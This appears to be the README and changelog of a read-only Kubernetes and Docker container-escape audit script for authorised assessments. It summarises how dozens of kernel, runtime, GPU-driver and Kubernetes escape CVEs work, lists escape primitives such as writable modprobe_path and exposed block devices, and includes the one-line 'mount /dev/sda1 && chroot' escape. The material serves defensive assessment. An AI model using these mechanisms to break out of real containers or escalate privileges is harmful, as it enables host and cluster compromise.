![Logo](k8s_logo.png)

![Version](https://img.shields.io/badge/version-4.8.10-blue)
![Checks](https://img.shields.io/badge/checks-78-blue)
![CVEs tracked](https://img.shields.io/badge/CVEs%20tracked-82-blue)
![License](https://img.shields.io/badge/license-CC%20BY--NC%204.0-lightgrey)
[![GitHub Sponsors](https://img.shields.io/github/sponsors/liamromanis101?label=Sponsor&logo=GitHub&color=db61a2)](https://github.com/sponsors/liamromanis101)

# K8s_container-escape-audit

Identify exploitable Kubernetes and Docker container escape paths before attackers do..

A bash script that runs inside a Docker or Kubernetes container and checks for escape vectors. Built for penetration testers and security teams doing container security assessments.

> For authorised security assessments only. Do not run this on systems you don't have explicit written permission to test.

> There will be frequent updates to the script and the CVE database, so ensure you come back regularly to check or visit the website: https://liamromanis101.github.io/K8s-container_escape_audit/

## Designed for

The Kubernetes Container Escape Audit tool is designed for organisations that need to understand whether a compromised container could lead to host or cluster compromise.

It is suitable for:

- Platform Engineering teams validating cluster hardening.
- DevSecOps teams integrating security into CI/CD pipelines.
- Kubernetes Administrators responsible for securing production clusters.
- Cloud Security Teams assessing container workloads across AWS, Azure and hybrid environments.
- Red Teams and Penetration Testers performing authorised security assessments.

### Commercial use

This tool is free for personal use, internal security assessments, open-source projects, and non-profit work. If you are using it as part of a commercial engagement — for example as a>

We are happy to discuss sponsorship arrangements for commercial users. Sponsorship helps fund continued development, CVE database maintenance, and new check coverage. If you or your o>

**GitHub Sponsors:** [github.com/sponsors/liamromanis101](https://github.com/sponsors/liamromanis101)

Sponsorship does not grant exclusivity or any change to the open licence for non-commercial users.


## What makes this different?

Most container security tools identify vulnerable packages or Kubernetes configuration issues.

Kubernetes Container Escape Audit focuses on exploitability:
- It evaluates whether an attacker who has already gained code execution inside a container could realistically escape that container, compromise the host, or move laterally through the cluster.
- Rather than simply reporting CVEs, it analyses the conditions required for exploitation and provides practical remediation guidance.

## What it does

`container_escape_audit.sh` v4.8.10 performs **77 always-on checks** (checks 1–60 and 62–78) and an opt-in check 61 (unauthenticated-service network probe enabled with `--network`), plus a config-driven CVE engine, covering: privileged configuration, dangerous capabilities, namespace isolation, filesystem mounts, kernel exposure, Kubernetes misconfigurations, cloud metadata access, kernel hardening posture, MAC confinement depth (AppArmor enforce/complain mode and kernel mediation, SELinux domain and MCS separation, active LSM stack composition), container-runtime escape surfaces (io_uring, kTLS/sockmap, Kata, KVM/arm64, KVM/x86 shadow-MMU via `/dev/kvm` reachability, DRM/GPU render nodes, XFS reflink, net/sched tc-actions), container runtime version detection, Docker Engine daemon-level authorization bypass detection, kernel live-patching detection (KernelCare, Canonical Livepatch, kpatch, Ksplice/uptrack — agents that patch CVEs without changing `uname -r`), OpenSSH *sshole detection on musl/Alpine images (CVE-2026-123158 password-auth bypass), kernel usermode-helper write primitives (modprobe_path / uevent_helper / binfmt_misc), host block-device node exposure, shared process namespace / inter-container visibility, host D-Bus / systemd socket exposure, writable root filesystem and `/proc/sysrq-trigger` posture, userspace-crypto (AF_ALG) reachability as a keyring-LPE / AF_ALG-CVE-family mitigation signal, NVIDIA GPU driver version checking (the NvRoot / ForgePtr / CVE-2026-47597 / CVE-2026-65152 GPU-container-escape CVEs — a class now exploited in the wild), gVisor sandbox detection (with host-kernel verdicts suppressed inside the sandbox, where `uname` is synthetic), Calico FlexVolume escape exposure, Kubernetes control-plane CVE exposure with per-identity preconditions, glibc setuid-LPE exposure inside the image, IPv6 reachability as a Use-After-Rebirth mitigation signal, kTLS reachability and loadability as a Dirty Wrap (CVE-2026-145930) mitigation signal, Sysbox runtime detection (SyncJack), runc/crun tmpcopyup exposure by container manager, optional opt-in detection of unauthenticated network services (Redis, etcd, Memcached, Docker API, Elasticsearch, MongoDB) reachable from the Pod, and an updateable database of **82 kernel, runtime and control-plane CVEs** — container-relevant escapes and privilege-escalations backdated to 2024, with landmark escapes earlier (DirtyCOW 2016 through the 2026 disclosures). The CVE engine performs **distro- and flavour-aware version checking**: it reads authoritative NVD version ranges and per-distribution fixed versions to return an accurate *vulnerable / not-affected / defer-to-vendor / unknown* verdict, rather than a naive kernel-version comparison, and derives a vendor alias from `/etc/os-release`'s `ID_LIKE` so Kubernetes-common node OSes without their own conf token (CloudLinux, Rocky, AlmaLinux, Oracle Linux, and the like) still resolve to the correct vendor tracker. All checks are strictly read-only — the script makes no changes to the system. The one capability that reaches beyond the local system is the opt-in `--network` probe, which makes outbound connections but is still non-destructive (connect-and-identify only).

Each finding comes with a structured report entry:

- **What it is**: the misconfiguration or exposure
- **Impact**: worst-case if exploited
- **Exploitability**: difficulty, tooling, real-world precedent
- **Recommendation**: specific remediation steps

The tool ships as two files that must sit in the same directory:

```
container_escape_audit.sh   # main script
cve_checks.conf             # CVE database (update this independently of the script)
```

One note on running as root: checks 1, 2, and 27 (privileged mode, dangerous capabilities, UID 0 mapping) will always produce findings when you run the script as root inside the container. That's expected and correct. Running as root without user namespace remapping is itself a meaningful finding, not a false positive.

## Releases and verification

Releases are published on GitHub with **SLSA Build Level 3 provenance**. Each release carries a signed `multiple.intoto.jsonl` attestation covering both `container_escape_audit.sh` and `cve_checks.conf`, so you can cryptographically confirm that the files you're about to run as root were built by this repository's release workflow and have not been tampered with. See [Verifying the download](#verifying-the-download) below. Because this tool is intended to run with elevated privileges during assessments, verifying provenance before each use is strongly recommended.

## Latest updates

### v4.8.10 — Dirty Wrap kTLS page-cache overwrite, Sysbox "SyncJack", runc/crun tmpcopyup races — 78 → 82 CVEs, new checks 77–78, check 49 false-negative fix

- **New CVE entry CVE-2026-145930 "Dirty Wrap"** (disclosed 2026-12-16; CVSS 7.8, rated **CRITICAL** like Copy Fail): a stale copy cursor in kTLS (`tls_sw_sendmsg_locked()`) lets an unprivileged user overwrite the page cache of any file they can read — e.g. a setuid-root binary — to get root. Public PoC; deterministic on ≥6.5; host root demonstrated from a **default Docker container** on Ubuntu 22.04/24.04. Every kernel since v4.20 until the 2026-12-14 stable fixes (6.1.195 / 6.6.165 / 6.12.122 / 6.18.68 / 7.3.9). Debian bookworm 6.1.195-1 / trixie 6.12.122-1 encoded; Ubuntu / RHEL (incl. 8.10's backported 4.18) / SUSE / Amazon defer to the vendor tracker.
- **New check 77 — `check_dirty_wrap_ktls`.** Decides reachability from the audited container and tests every mitigating factor: kTLS ULP **denied by seccomp/LSM**; `tls` **not loaded and not loadable from here** (no CAP_NET_ADMIN auto-load, user namespaces restricted — on Debian the exploit loads `tls` itself through userns/bonding); kernel with **no module support and kTLS not built in**. Flags the case module blocking cannot fix: **`CONFIG_TLS=y`** (built in). Publishes `MITIGATION_CVE-2026-145930`, so the engine reports a version-vulnerable kernel as *mitigated* (LOW) only when the test passes. A host-side `install tls /bin/false` is invisible from a container and is never assumed.
- **New check 78 — `check_sysbox_syncjack` (CVE-2026-138002 "SyncJack", CVSS v4 7.1, + GHSA-29f3-v999-h2q5).** sysbox-mgr syncs special volumes (e.g. `/var/lib/docker`) out as host root and followed a symlink planted by container root; the companion sysbox-runc bug reads outside the container via an inner `daemon.json` `data-root` containing `..`. Chained, they gave host root on a shared AI-agent cloud. Detects Sysbox from inside the container (sysbox-fs FUSE mount over `/proc/sys` — LXCFS never covers it; `sysboxfs` source; `/var/lib/sysbox` mount roots) and tests the observable factors: **container root** (needed for the symlink swap), **special volumes actually mounted** (the sync-out path), and a **traversing inner `data-root`** (HIGH — precondition and malicious-image indicator). The Sysbox release (fixed CE 0.7.2 / EE 0.7.10 / Docker Desktop 4.101.0) and the `--allow-immutable-unmounts=false` / `--disable-inner-image-preload` workarounds are not visible inside the container and are reported as confirm-on-node.
- **Check 52 extended — runc CVE-2026-151720 (GHSA-xvf6-j2xc-68w3, CVSS v4 7.3) and crun CVE-2026-133553 (GHSA-pr58-cg48-f76c, CVSS 7.8).** Both are tmpcopyup symlink races that let a container sharing a writable volume read/write host files. Version verdicts (runc fixed 1.4.5 / 1.5.4 / 1.6.1, 1.3.x and older never; crun fixed 1.32; check 52 now also finds crun), then the deciding mitigating factor: the **container manager**, read from cgroups — **Docker and containerd (incl. Kubernetes) never use tmpcopyup** (reported LOW), Podman and CRI-O do. Also weighs **writable volume mounts** and **user-namespace remap** (limits, does not fix).
- **Corrections:** gVisor (check 72, CVE-2026-96812 entry) no longer says the DirectFS fix "was bypassed on release day" — the DirectFS flaw was fixed in release-20261116.0 and a bypass *report* filed 2026-12-02 is still under vendor review (unconfirmed). CVE-2026-52910's KEV date corrected to 2026-12-09.
- **Check 49 fix (false negative).** The kTLS probe runs on an unconnected socket, where a **loaded** `tls` ULP answers `ENOTCONN`; check 49 counted that as "blocked", so it reported kTLS as unreachable on exactly the hosts that load `tls` at boot. It now counts ENOTCONN as reachable. The probe is also **side-effect free**: it is skipped when `tls` is not loaded and the process holds CAP_NET_ADMIN, where the probe itself could auto-load the module host-wide. Checks 49 and 77 share the probe (`_ktls_probe`).

### v4.8.9 — Calico FlexVolume escape, gVisor escape chain, Kubernetes control-plane CVEs, Use-After-Rebirth, glibc setuid LPE — 71 → 78 CVEs, 5 new checks (72–76)

Covers the week of 2026-12-04 → 12-12. Every new check tests the vulnerable condition **and every mitigating factor observable from inside the container**, and reports *mitigated* as its own (LOW) verdict rather than passing silently. Check count **71 → 76**; CVE database **71 → 78**.

- **New check 72 — `check_gvisor_sandbox` (CVE-2026-96812 + Xint's 4-bug systrap/DirectFS chain).** Detects gVisor from inside the sandbox (dmesg banner, synthetic `/proc/version`). The runsc release is not visible inside the sandbox, so the verdict is a MEDIUM "confirm runsc ≥ release-20261130.0 (and track the reported, still-unconfirmed DirectFS-fix bypass) on the node", never a pass. **Engine fix:** inside gVisor, `uname -r` is synthetic, so every host-kernel CVE verdict was previously meaningless (wrong in both directions). Kernel CVEs are now reported as *not assessable inside gVisor* with guidance to audit the node.
- **New check 73 — `check_calico_flexvolume` (CVE-2026-129109, CVSS 9.4).** The FlexVolume driver that default Tigera-operator installs put on every Linux node lets any user who can create a pod in a non-`restricted` namespace mount the host root filesystem. Tests: Calico presence (169.254.1.1 pod gateway; `calico-node` DaemonSet / Tigera `Installation`), version and edition (OSS 3.32.4 / 3.33.1, Enterprise 3.22.9 / 3.23.4), and the mitigations: **FlexVolume driver absent/disabled** (`flexVolumePath: None`), **this identity cannot create pods/workloads** (SSAR), **namespace enforces PSA `restricted`** (`baseline` does not block it), and **no cluster-wide pod-create** (which would sidestep a per-namespace PSA). CRITICAL only when every precondition holds.
- **New check 74 — `check_k8s_controlplane_dec2026` (CVE-2026-124275 kube-apiserver CRD JSONPath RCE, CVSS 8.0; CVE-2026-126533 garbage-collector token leak, CVSS 8.8).** API server version vs 1.37.4 / 1.36.8 / 1.35.12 (1.34 and older: no fix; `-eks-`/`-gke.` builds defer to the provider bulletin); **per-identity preconditions** (CRD create/update/patch; any namespaced create that can set `ownerReferences`); and whether the upstream ValidatingAdmissionPolicies (`disallow-crd-printer-column-range`, `restrict-ownerreference-names`, `deny-garbage-collector-proxy`) exist **and are bound** — an unbound policy is called out explicitly.
- **New check 75 — `check_glibc_output_charset` (CVE-2026-136270, CVSS 7.8).** 26-year-old glibc setuid LPE (glibc 2.2–2.44). Package-aware verdict for Ubuntu 26.10/26.04/24.04/22.04 and Debian trixie/bookworm; RPM distros defer to vendor; musl ⇒ N/A. Mitigations tested: **already root** (no escalation), **no_new_privs** (blocks it outright), **no setuid-root binaries**, **nosuid rootfs**, **no translated message catalogs** (precondition of the published technique), user-namespace remap.
- **New check 76 — `check_use_after_rebirth_posture` + CVE entries CVE-2026-143204 / CVE-2026-143466 (Use-After-Rebirth, public root PoCs, no user namespace needed).** Kernel-version entries with per-branch fixes (143204: 6.1.194 / 6.6.164 / 6.12.120 / 6.18.66 / 7.3.7; 143466: …/6.12.121 / 6.18.67 / 7.3.8). Check 76 tests whether `AF_INET6` sockets can be created — the only interim control for 143466 — and the engine now **downgrades a version-vulnerable verdict to LOW "mitigated"** when a check publishes a tested mitigation (`MITIGATION_<CVE>` state key). Supporting evidence: an `IPV6_ADDRFORM` probe on a never-connected socket (rejected before any conversion).
- **Exploited-in-the-wild updates:** **CVE-2026-52910** (reuseport cBPF UAF) added to **CISA KEV** on 2026-12-10 after LLM-assisted exploitation attempts — `itw=yes`, `cisa_kev=yes`. **CVE-2026-53362** corrected to `itw=yes` (it has been on KEV since 2026-08-27; `itw=no` contradicted `cisa_kev=yes`).
- **Engine fixes:** (1) `manual` CVE entries owned by a dedicated check no longer emit a second, static advisory finding (`CVE_OWNER_<CVE>`); (2) `mitigation=none  # comment` was not recognised as "none" (prose fields keep inline comments), mis-rendering two existing entries — fixed; (3) `cve_checks.conf`'s `# Last updated:` trailer was stale (2026-10-13 vs `cve_release.txt` 2026-12-08), so `--check-updates` always reported a CVE update — now in step.
- All new probes are read-only: Kubernetes calls are GETs and SelfSubjectAccessReviews; socket probes open and close.

### v4.8.8 — runc restore escape, more NVIDIA GPU-driver CVEs (now exploited in the wild), kernel keyring LPE — 65 → 71 CVEs

Adds a new runc container-escape, three more NVIDIA GPU-driver escape CVEs, a kernel keyring LPE with a public PoC, and a containerd DoS; extends check 70's driver-version logic for the December NVIDIA bulletin. **The NVIDIA GPU-driver escape class is now exploited in the wild** — the Dec 2026 NHN Cloud breach used NVIDIA GPU driver flaws to escape GPU containers into hypervisors. Check count **70 → 71** (check 70 extended, new mitigation check 71 added); CVE database **65 → 71**.

- **Check 70 extended for CVE-2026-65152.** NVIDIA's 2026-12-07 bulletin fixes CVE-2026-65152 (CVSS 8.8, kernel-mode driver, CWE-863) at **580.196.11 / 595.112.13 / 620.73.04** — *higher* fix points than NvRoot/ForgePtr, so a driver patched for those can still be vulnerable here. Check 70 now carries a third verdict track for 65152 and no longer reports "all clear" on a ForgePtr/NvRoot-fixed-but-65152-pending driver; it also folds CVE-2026-47597 into the NvRoot-family verdict (shared fix versions) and flags the **R575 branch (no fix)**.
- **CVE-2026-119101 (runc CRIU restore) — HIGH (7.9).** A symlink in a malicious image whose resolved name embeds `]:` shifts runc's `mnt[KEY]:VAL` CRIU boundary, so a checkpoint **restore** bind-mounts an attacker-chosen host path read-write with runc running as root. Needs root runc + CRIU + a restore of an untrusted image; rootless unaffected. **Actively detected (not just tracked):** check 52 now compares the detected runc version against the per-branch fixes (**1.3.7 / 1.4.4 / 1.5.3 / 1.6.0-rc.2**; 1.1.x/1.2.x no backport) and emits a definitive finding — **HIGH** when runc is vulnerable *and* CRIU (the required precondition) is present, **MEDIUM** when vulnerable but CRIU isn't detected. `component=runc`.
- **CVE-2026-65152 (NVIDIA kernel-mode driver) — HIGH (8.8).** Incorrect authorization lets a local unprivileged process with GPU device access modify host-shared read-only memory → container escape / LPE. Fixed 580.196.11 / 595.112.13 / 620.73.04.
- **CVE-2026-47597 (NVIDIA open GPU kmod UAF) — HIGH (NVIDIA 7.8 / ZDI 8.8).** GPU container → host root; shares the NvRoot fix versions; **R575 has no fix**.
- **CVE-2026-47595 "Bad UVM" (NVIDIA) — HIGH (7.5).** Unprivileged write to read-only memory via UVM permissions; container escape. Sept-30-bulletin fix family.
- **CVE-2026-99567 (assoc_array keyring LPE) — HIGH (7.8), public PoC.** Keyring tree-corruption makes a concurrent reader mis-handle an attacker object; quota accounting overwrites effective capabilities → local root, no special privs/namespaces. ~88% PoC success. Introduced 3.13; fixed 5.10.275 / 5.15.226 / 6.1.193 / 6.6.163 / 6.12.118 / 6.18.64 / 7.3.5. `kernel_version`.
- **CVE-2026-95839 (containerd DoS) — MEDIUM (7.1).** A malformed-digest image crashes containerd on pull; in Kubernetes, kubelet retries loop it into worker-node disruption. Fixed 2.2.10 / 2.3.7 / 2.4.2. `component=containerd` (not an escape).
- The three individual NVIDIA CVE entries carry `itw=no` because the specific CVE used in the NHN Cloud breach was not published, while their notes record that the **class is known-exploited** — the honest split.

**Mitigation testing** (the tool finds issues *and* verifies the controls that neutralize them — strictly read-only, no offensive testing):
- **New check 71 — `check_afalg_mitigation` (AF_ALG reachability).** Tests whether unprivileged **AF_ALG** (userspace crypto, socket family 38) is reachable — the researcher-named interim mitigation for CVE-2026-99567 is to block it, and it is also the attack surface for the AF_ALG CVE family (Copy Fail CVE-2026-31431, CVE-2025-39964). **Blocked ⇒ OK** (mitigation in place); **reachable ⇒ LOW** hardening finding with the seccomp/`algif`-blacklist remediation. The probe is a pure capability check — it opens an AF_ALG socket and immediately closes it: no `bind()`, no algorithm, no crypto operation, no exploitation.
- **CVE-2026-119101 mitigations tested:** check 52 gates severity on whether **CRIU** (the required precondition) is present; the **rootless/userns** mitigation (rootless runc is unaffected) is reported by check 27 (`ROOT_UNMAPPED` / user-namespace remapping).
- **NVIDIA GPU mitigations tested:** check 70 reports whether `/dev/nvidia*` is exposed at all (no exposure ⇒ not reachable) in addition to the driver version.
- **containerd CVE-2026-95839** is version-tested in check 52 (definitive finding), not advisory-only.

### v4.8.7 — NVIDIA GPU driver checking (check 70): NvRoot & ForgePtr — 63 → 65 CVEs

Adds detection for the two NVIDIA Linux GPU **driver** container-escape bugs disclosed 2026-11-12 by Stealthium. Both turn a GPU-enabled container into **host root with only access to the NVIDIA device nodes** — no privileged container, no `CAP_SYS_ADMIN` — so they matter on every GPU/ML node and rented-GPU multi-tenant host. Check count **69 → 70**; CVE database **63 → 65**.

- **New check 70 — `check_nvidia_gpu_driver` (NvRoot / ForgePtr).** Detects NVIDIA device nodes in the container (`/dev/nvidia0…`, `/dev/nvidiactl`, `/dev/nvidia-uvm`, `/dev/nvidia-caps`, `/dev/nvidia-modeset`), reads the live driver version (`/sys/module/nvidia/version`, `/proc/driver/nvidia/version`, or `nvidia-smi`), and verdicts it against the per-CVE fixed releases. These are **driver-version** bugs, so they can't live in the kernel-version CVE engine — the check reads the driver version directly and flags HIGH when vulnerable (and MEDIUM when a GPU is exposed but the version can't be read). Read-only: it opens no GPU device and triggers nothing. Distinct from NVIDIAScape / Container Toolkit (CVE-2025-23266, check 25) and generic DRM render nodes (check 54) — updating runc/the toolkit does **not** fix these.
- **CVE-2026-47591 (NvRoot) — HIGH (NVIDIA 7.8; Stealthium 9.3).** GPU-side permission-check flaw in the memory-pinning path: the driver validated only the CPU-side permission, allowing a GPU-writable mapping of a CPU-read-only page → write to the page cache of read-only host files (e.g. a setuid binary) → host root. Present since 515.43.04 (2022); fixed per branch (610.57.04 / 595.91.07 / 580.178.04); branches R565/R570/R575/R590 were unfixed at disclosure.
- **CVE-2026-47501 (ForgePtr) — HIGH (NVIDIA 7.8).** Missing error check in the event-buffer setup path converts a caller-supplied handle to a kernel pointer without validation → arbitrary-decrement/write primitive; with a KASLR leak, container → host root. Present since 515.43.04; fixed in 615.71.09.
- Both are `check_type=manual` entries (driver-version, not kernel) cross-referencing check 70. NVIDIA's 2026-09-30 bulletin has the authoritative per-branch fixed builds; Phoronix reports ~25 more NVIDIA driver CVEs still to be published, and check 70 is structured so new thresholds slot straight in.

### v4.8.6 — Infinity Core kernel LPE/escape cluster (6 CVEs) + 6 new checks (64–69) — 57 → 63 CVEs

Adds the **Infinity Core** cluster — six Linux kernel flaws disclosed October 2026 by Hyunwoo Kim (V4bel), all with public PoC exploits, five chained to root **and container escape** — plus six new read-only checks closing classic escape-primitive and hardening gaps. Check count **63 → 69**; CVE database **57 → 63**.

**New checks (all strictly read-only):**
- **Check 64 — kernel usermode-helper write primitives.** The escape siblings of `core_pattern` (check 34): writability of `/proc/sys/kernel/modprobe` (modprobe_path), `/sys/kernel/uevent_helper`, and `/proc/sys/fs/binfmt_misc/register` — each runs an attacker path as root on the host when the triggering event fires. CRITICAL / HIGH.
- **Check 65 — host block-device node exposure.** Enumerates block special files in `/dev` (`sd*`, `nvme*`, `vd*`, `xvd*`, `dm-*`, `mapper/*`, `md*`, `mmcblk*`) — the classic `mount /dev/sda1 && chroot` escape. CRITICAL.
- **Check 66 — shared process namespace / inter-container visibility.** Detects sibling-container processes in this PID namespace (Kubernetes `shareProcessNamespace` / `--pid=container:`), a lateral path to a neighbour's secrets; defers host-PID to check 3. MEDIUM.
- **Check 67 — host D-Bus / systemd private socket exposure.** `/run/dbus/system_bus_socket`, `/run/systemd/private` and similar — a mounted host service bus is a direct escape. HIGH.
- **Check 68 — writable container root filesystem.** Reads `/proc/self/mountinfo` for `ro`/`rw` (no write probe); flags `readOnlyRootFilesystem` not in effect. MEDIUM.
- **Check 69 — `/proc/sysrq-trigger` writability.** Host-wide DoS (crash/reboot/kill-all from a container). MEDIUM.

**Infinity Core CVEs (Hyunwoo Kim / V4bel, Oct 2026; public PoCs):**
- **CVE-2026-98260** — POSIX CPU timers UAF (exec/de_thread race); LPE + container escape. Introduced 5.7; fixed 6.6.158 / 6.12.112 / 6.18.54 / 7.2.8. HIGH.
- **CVE-2026-98256** — sigqueue UAF (exec/PID-swap race); LPE + container escape. Introduced 6.15; fixed 6.18.54 / 7.2.8. HIGH.
- **CVE-2026-89754** — mm pagewalk OOB write (`mincore`/`madvise`) → overwrites `struct cred`; LPE + container escape. Fixed 6.18.50 / 7.2.4. HIGH.
- **CVE-2026-80775** — futex hash UAF (shared mm, nested vfork) → page-cache overwrite of `passwd`; LPE + container escape. Introduced 6.17; fixed 6.18.47 / 7.1.11 / 7.2.1. HIGH.
- **CVE-2026-98385** — scheduler-cache UAF (freed `mm_struct`), gated on `CONFIG_SCHED_CACHE` + multi-LLC; LPE + container escape. 7.2 line; fixed 7.2.9. HIGH.
- **CVE-2026-97941** — SLUB partial-list ABA corruption; **DoS-only** (kernel panic), no privesc chain. 7.2 line; fixed 7.2.7. **LOW** (scored honestly rather than at the 7.8 one source listed; kept in pending any escalation chain).

CVSS across the five LPE bugs is disputed/pending (sources split 7.0/6.3/7.8, NVD pending) — encoded at HIGH with `VERIFY` recorded. All six are `kernel_version` entries: vanilla kernels get a definitive verdict, distro kernels defer to the vendor tracker.

### v4.8.5 — OpenSSH *sshole detection (check 63) + two critical kernel CVEs — 55 → 57 CVEs

Adds a dedicated local check for the Alpine/musl OpenSSH authentication bypass (*sshole), plus two critical kernel CVEs carried into the database since v4.8.4. Check count **62 → 63** (new always-on check 63); CVE database **55 → 57 entries**.

- **New check 63 — `check_sshole` (OpenSSH *sshole, CVE-2026-123158).** A read-only, detection-only audit for the OpenSSH password-authentication bypass on musl libc (Alpine, OpenWrt, Buildroot/Yocto), ported from the author's [MaSSHole](https://github.com/liamromanis101/MaSSHole) `--local` mode. On musl, sshd's own password check (used when built/run **without PAM**) accepts an oversized (257–1024 byte) password for accounts whose `/etc/shadow` field is `*` (no password). Highly relevant to Kubernetes, where a large share of images are Alpine-based. The check layers: sshd present → musl vs glibc (glibc ⇒ not affected) → patch level (Alpine package per-branch, or upstream ≥ 10.6p2, with the ambiguous `10.6` banner and deleted/stale-binary cases handled) → `UsePAM` / `PasswordAuthentication` / `PermitRootLogin` via `sshd -T` → accounts with a `*` shadow field reachable via password auth (per-user `sshd -T -C` Match evaluation) → log indicators of compromise. Verdicts: **CRITICAL** on confirmed IOC, **HIGH** on a fully-exposed account (CVE-2026-123158, CVSS 8.1, exploited in the wild), **MEDIUM** for unpatched-but-conditions-unmet and patched-needs-restart. It **never sends a password and never attempts the bypass**; it publishes `SSHOLE_*` state (see `--dump-state`).
- **CVE-2026-99999 (PwnEscape) — CRITICAL (CVSS 9.3).** A validation flaw in the Linux **host** kernel's IPv4 output path (`virtio_net_hdr_to_skb` → `ip_do_fragment` / `skb_checksum_help`) — **not** in KVM itself. A guest-supplied `virtio_net_hdr` with a malicious `csum_start`/`csum_offset` makes the host rewrite the IPv4 IHL and disclose/overwrite kernel heap. Primarily a **KVM/Firecracker guest→host escape**; tracked here for its documented (unreproduced) **local container path** via an unprivileged user namespace + `tun`/`AF_PACKET`, flagged for rootless-container CI runners — the same rationale by which Zapscape/Januscape are tracked. ~18-year-old bug (introduced 2.6.27); fixed commit `6785011f8b16` (mainline 7.3; stable 5.10.272 / 5.15.223 / 6.1.190 / 6.6.159 / 6.12.113 / 6.18.57 / 7.2.11). `kernel_version` check. The `99999` identifier is the universally-circulated one but looks like a placeholder — carries a `[VERIFY CVE ID]` note pending a possible canonical reassignment.
- **CVE-2026-98432 (IPv4 TCP inet_opt/ireq_opt UAF) — CRITICAL (CVSS 9.8).** A use-after-free race in the IPv4 TCP stack: IP options on an incoming connection are freed with `kfree()` while another CPU still reads them. **Remote, unauthenticated** code execution as root — a SYN carrying IPv4 options to a listening TCP port, then a retransmission. Not MPTCP-specific (MPTCP was only the vector in the demonstrated exploit). Tracked as **node posture**, not a from-container escape: an unpatched node with a reachable IPv4 TCP listener is remotely rootable, which collapses container isolation on that node. Introduced 4.4; fixed commit `e3f33b0a1d89` (mainline 7.3; stable 5.10.272 / 5.15.223 / 6.1.190 / 6.6.159 / 6.12.113 / 6.18.56 / 7.2.10). `kernel_version` check. No public exploit (the root exploit was reported by Anthropic on 2026-10-27 but not released).

### v4.8.4 — Kubernetes node-OS coverage + kernel live-patching awareness (check 62) — 53 → 55 CVEs

Makes the distro-aware CVE verdict logic correct on the Linux distributions commonly used as Kubernetes nodes, teaches the tool that a kernel's version string is not the whole story when a live-patching agent is running, and adds two container-relevant CVEs with public kernelCTF exploits. Check count **61 → 62** (new always-on check 62); CVE database **53 → 55 entries**.

- **New check 62 — `check_live_patching` (kernel live-patching status).** Detects **KernelCare/kcarectl, Canonical Livepatch, kpatch, Ksplice/uptrack**, and native `/sys/kernel/livepatch`. These patch CVEs **without changing `uname -r`**, so a purely version-based verdict can be stale in either direction. When an agent is present the check records the **effective patch level** (e.g. `kcarectl --uname`) and appends a note to every version-based CVE verdict: *"live-patching active — confirm via the live-patch tool, not uname."* Strictly read-only — it queries agent status only, applies nothing.
- **`ID_LIKE` family aliasing for Kubernetes node OSes.** `detect_running_system()` now derives a vendor alias from `/etc/os-release`'s `ID_LIKE` when a distro has no explicit alias: RHEL-family IDs (`cloudlinux`, `rocky`, `almalinux`, `oracle`, …) alias to `rhel`; Debian-family to `debian`; SUSE-family to `suse`. A node OS the CVE database has no direct row for now matches the correct `vendor_defer` tracker and returns a **`defer`** verdict ("consult the vendor advisory") rather than an unhelpful **`unknown`**. Validated on CloudLinux 8 (`ID_LIKE=rhel`, kernel `4.18.0-553.el8`): the recent container-escape CVEs — including the actively-exploited CVE-2026-80521 — now defer to the vendor advisory instead of reporting "unknown".
- **CVE-2026-43501 (Route of Root) — HIGH.** Memory corruption in the Linux IPv6 **RPL segment-routing header (SRH)** receive path (`net/ipv6/exthdrs.c`), the successor to "Route of Death" (CVE-2023-2156) in the same code lineage. A crafted IPv6 RPL packet corrupts kernel memory; the public Google **kernelCTF** exploit develops this into local root **and** a container escape via a `core_pattern` overwrite. Vulnerable **5.7 → 7.1-rc1**; fixed in 7.1 (commit `9e6bf146b559`, backported from 2026-06-16). No official CVSS assigned yet — held at HIGH, `cvss=VERIFY`. `kernel_version` check; distro verdicts defer to the vendor tracker.
- **CVE-2025-39964 (AF_ALG concurrent-write race) — HIGH / disputed CVSS.** A race between concurrent `af_alg_sendmsg()` writers on one AF_ALG crypto socket (`crypto/af_alg.c`) corrupts socket state. This is the StarLabs "$113,337 AF_ALG LPE found *before* Copy Fail" — **distinct** from Copy Fail (CVE-2026-31431, the AF_ALG page-cache bug); same subsystem, different flaw, do not deduplicate. Present since Linux 2.6.38 (2011); fixed by commit `1b34cbbf4f01`. Container escape to host root demonstrated in **kernelCTF**; public PoC. CVSS disputed across sources (**Red Hat 7.3 / cve.org 7.8 / NVD 5.5**) — encoded at Red Hat's 7.3 with the spread recorded. Deliberately carries **no `upstream_ranges`** (the vanilla fixed version is not yet confirmed): a range-less entry would make the vanilla path fall through to a closed-world "not-affected" silent pass, so the verdict instead routes to **defer** (distro tracker) or **unknown** — never a silent pass — leaning on the fix commit + vendor advisories rather than a naive version compare.

### v4.8.2 — Check 30 expanded: full RBAC escalation-path coverage

Broadens the Kubernetes RBAC active-probing check (check 30) from 8 `SelfSubjectAccessReview` probes to **26**, closing real gaps where a dangerous service-account permission previously read as clean. Script-logic change; check count unchanged at **60** (+ opt-in 61), CVE database unchanged at **53**. Still strictly read-only — every probe asks the API "am I allowed to…" and performs no action.

- **New escalation paths now detected:** `escalate` on roles/clusterroles (the guardrail-bypass verb — previously missed entirely); the full binding set (`create clusterrolebindings`, `create rolebindings`, alongside the existing `bind`); the full impersonation set (`impersonate groups` — i.e. `system:masters` = instant cluster-admin — and `impersonate serviceaccounts`, not just `users`); `nodes/proxy` (kubelet API on every node); the workload-controller family (`create`/`patch deployments`, `create` statefulsets / replicasets / jobs / cronjobs / replicationcontrollers — each runs a pod spec under that workload's SA); `create pods` in the pod's *own* namespace (not just kube-system); and the secondary info-disclosure set (`get configmaps`, `pods/log`, `pods/portforward`).
- **Admission-control caveat in the finding.** Workload-creation paths equal node-root only if admission control doesn't block a privileged `hostPath` pod; the finding now says so explicitly and recommends reading it alongside Pod Security Admission / Kyverno-Gatekeeper posture, rather than implying `create pods` is automatically root-on-node.
- **Reachability pre-flight.** A short read-only call to the API server's `/version` now gates the probe set, so the 26 probes are skipped cleanly (and quickly) when the API isn't reachable from the pod, instead of each request timing out.

### v4.8.1 — DepthFirst container-escape CVEs added (CVE-2026-80521, CVE-2026-52910) — 51 → 53 entries

Adds the two unprivileged container-escape use-after-frees from DepthFirst's *"Containers Are No Longer a Security Boundary"* disclosure (2026-09-22), both with public PoCs in `github.com/Markakd/Container_escape`. **CVE database 51 → 53 entries**; check count unchanged at **60** (+ opt-in check 61). Conf-only change plus a version bump to mark the release; no script-logic change.

